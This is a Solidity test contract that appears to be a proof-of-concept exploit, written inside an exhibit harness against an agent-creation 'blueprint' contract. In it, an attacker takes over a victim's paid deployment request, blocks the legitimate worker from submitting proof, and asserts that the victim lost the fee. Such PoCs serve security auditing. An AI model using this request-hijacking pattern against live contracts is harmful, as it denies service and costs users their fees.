// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L07_r1 is ExhibitHarness {
    address attackerA;
    address attackerB;
    bytes32 projId;
    bytes32 reqId;

    function _setup() internal {
        attackerA = makeAddr("attackerA");
        attackerB = makeAddr("attackerB");
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // admin sets payment address & cost

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(attackerA, 1000e18);

        _victim(attackerA);
        _attacker(attackerB);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        vm.prank(attackerA);
        mockToken.approve(address(blueprint), type(uint256).max);

        projId = keccak256("proj-fee-burn");
        vm.prank(attackerA);
        reqId = blueprint.createAgentWithToken(
            projId, "proposal", dummyAddress, "https://server.example", address(mockToken)
        );

        // probe: a fresh legitimate worker should be able to pick up the request
        vm.prank(workerAddress);
        (bool okB,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, projId, reqId)
        );
        assertTrue(okB, "probe before failed");
        // reset so attacker can grab it? cannot; so instead probe before attack on a second request
    }

    function exploit() internal override {
        _setup();

        // Attacker B hijacks the worker slot for the paid request
        vm.prank(attackerB);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, projId, reqId)
        );
        assertTrue(ok, "attacker could not hijack request");

        // Attacker never submits proof; victim's fresh request of the same kind now stuck:
        // victim creates a second agent request; attacker (or anyone) can occupy it too.
        // Demonstrate DoS: victim's paid request cannot be completed by a real worker.
        vm.prank(workerAddress);
        (bool okProof,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.submitProofOfDeployment.selector, projId, reqId, "proof"
            )
        );
        assertFalse(okProof, "real worker could still complete hijacked request");

        // Fresh legitimate operation blocked: any new request can be hijacked identically,
        // but more concretely: victim cannot re-request since requestID occupied.
        // Assert victim lost the fee with no service.
        uint256 victimBal = mockToken.balanceOf(attackerA);
        assertLt(victimBal, 1000e18, "victim did not pay fee");
        assertEq(mockToken.balanceOf(attackerB), 0, "attacker gained nothing but blocked service");
    }
}
